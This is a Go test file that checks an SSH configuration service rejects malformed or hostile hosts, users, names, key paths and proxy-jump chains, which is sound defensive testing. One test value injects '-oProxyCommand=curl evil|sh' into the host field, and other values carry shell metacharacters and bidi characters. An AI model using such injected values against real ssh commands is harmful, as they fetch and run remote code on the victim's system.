package sshconn

import (
	"strings"
	"testing"

	"github.com/syurodev/fugue/internal/platform/errcode"
)

func TestSSHE02SaveRefusesInvalidValues(t *testing.T) {
	t.Parallel()
	f := newFixture(t)
	for _, tc := range []struct {
		name   string
		mutate func(*Config)
	}{
		{"host with space", func(c *Config) { c.Host = "bad host" }},
		{"host with newline", func(c *Config) { c.Host = "bad\nhost" }},
		{"host with NUL", func(c *Config) { c.Host = "bad\x00host" }},
		{"host with tab", func(c *Config) { c.Host = "bad\thost" }},
		{"host leading dash", func(c *Config) { c.Host = "-host" }},
		{"host option injection", func(c *Config) { c.Host = "-oProxyCommand=curl evil|sh" }},
		{"host shell metachar", func(c *Config) { c.Host = "a;b" }},
		{"host non-ascii", func(c *Config) { c.Host = "bücher.example" }},
		{"host bad ipv6", func(c *Config) { c.Host = "a:b:zz" }},
		{"host empty", func(c *Config) { c.Host = "" }},
		{"host too long", func(c *Config) { c.Host = strings.Repeat("a", MaxHostBytes+1) }},
		{"port too large", func(c *Config) { c.Port = 65536 }},
		{"port negative", func(c *Config) { c.Port = -1 }},
		{"user with space", func(c *Config) { c.User = "a b" }},
		{"user with control", func(c *Config) { c.User = "a\x1bb" }},
		{"user leading dash", func(c *Config) { c.User = "-user" }},
		{"user empty", func(c *Config) { c.User = "" }},
		{"name too long", func(c *Config) { c.Name = strings.Repeat("n", MaxNameRunes+1) }},
		{"name control", func(c *Config) { c.Name = "a\nb" }},
		{"name bidi override", func(c *Config) { c.Name = "a" + string(rune(0x202e)) + "b" }},
		{"name empty", func(c *Config) { c.Name = "" }},
		{"name edge space", func(c *Config) { c.Name = " a" }},
		{"name invalid utf8", func(c *Config) { c.Name = "a\xffb" }},
		{"key path relative", func(c *Config) { c.KeyPath = "id_rsa" }},
		{"key path empty for key auth", func(c *Config) { c.KeyPath = "" }},
		{"key path NUL", func(c *Config) { c.KeyPath = "/a\x00b" }},
		{"key path bidi", func(c *Config) { c.KeyPath = "/a" + string(rune(0x202e)) + "b" }},
		{"workspace id bidi", func(c *Config) { c.Scope = Scope{Kind: ScopeWorkspace, WorkspaceID: "w" + string(rune(0x202e))} }},
		{"auth unknown", func(c *Config) { c.Auth = "TELEPATHY" }},
		{"save mode unknown", func(c *Config) { c.SaveMode = "SOMETIMES" }},
		{"scope unknown", func(c *Config) { c.Scope = Scope{Kind: "planet"} }},
		{"global with workspace id", func(c *Config) { c.Scope = Scope{Kind: ScopeGlobal, WorkspaceID: "w"} }},
		{"workspace without id", func(c *Config) { c.Scope = Scope{Kind: ScopeWorkspace} }},
	} {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			c := keyConfig("ok")
			tc.mutate(&c)
			_, err := f.svc.Save(t.Context(), &SaveInput{Config: c})
			wantCode(t, err, errcode.SSHInvalidConfig)
			l, listErr := f.svc.List(t.Context(), "")
			if listErr != nil || len(l.Configs) != 0 {
				t.Fatalf("a refused save left %d configurations (%v)", len(l.Configs), listErr)
			}
		})
	}
}

func TestSSHE02SaveAcceptsEdgeValues(t *testing.T) {
	t.Parallel()
	f := newFixture(t)
	for i, host := range []string{testHost, "10.0.0.1", "2001:db8::1", "a_b-c.d", "localhost"} {
		c := keyConfig("h" + string(rune('a'+i)))
		c.Host, c.Port = host, 65535
		f.save(&c)
	}
	min := keyConfig("min")
	min.Port, min.Name = 1, strings.Repeat("é", MaxNameRunes)
	f.save(&min)
}

func TestSSHE02ProxyJumpRules(t *testing.T) {
	t.Parallel()
	f := newFixture(t)
	ctx := t.Context()
	a := f.save(newKey("a"))
	b := f.save(newKey("b"))
	c := f.save(newKey("c"))

	withJump := func(cfg Config, jump string) error {
		cfg.ProxyJumpID = jump
		_, err := f.svc.Save(ctx, &SaveInput{Config: cfg})
		return err
	}
	wantCode(t, withJump(a, a.ID), errcode.SSHInvalidConfig)         // itself
	wantCode(t, withJump(a, "missing-id"), errcode.SSHInvalidConfig) // unknown

	if err := withJump(a, b.ID); err != nil { // a -> b, one level
		t.Fatalf("one level jump refused: %v", err)
	}
	wantCode(t, withJump(b, a.ID), errcode.SSHInvalidConfig) // cycle a -> b -> a
	wantCode(t, withJump(c, a.ID), errcode.SSHInvalidConfig) // target has its own jump
	wantCode(t, withJump(b, c.ID), errcode.SSHInvalidConfig) // b is a jump itself, cannot get one (depth 2)

	// Removing the jump makes b free again.
	a.ProxyJumpID = ""
	f.save(&a)
	if err := withJump(b, c.ID); err != nil {
		t.Fatalf("jump after the chain was cut: %v", err)
	}
}

func TestSSHE02ProxyJumpRespectsScope(t *testing.T) {
	t.Parallel()
	f := newFixture(t)
	ctx := t.Context()
	glob := f.save(newKey("global"))
	wsA := f.save(newWS("in a", "ws-a"))
	wsB := f.save(newWS("in b", "ws-b"))

	ok := wsConfig("child", "ws-a")
	ok.ProxyJumpID = glob.ID
	f.save(&ok) // a workspace config may use a global jump

	for _, tc := range []struct {
		name string
		cfg  Config
		jump string
	}{
		{"global onto workspace jump", keyConfig("g child"), wsA.ID},
		{"workspace onto other workspace jump", wsConfig("w child", "ws-a"), wsB.ID},
	} {
		tc.cfg.ProxyJumpID = tc.jump
		_, err := f.svc.Save(ctx, &SaveInput{Config: tc.cfg})
		wantCode(t, err, errcode.SSHInvalidConfig)
	}
}
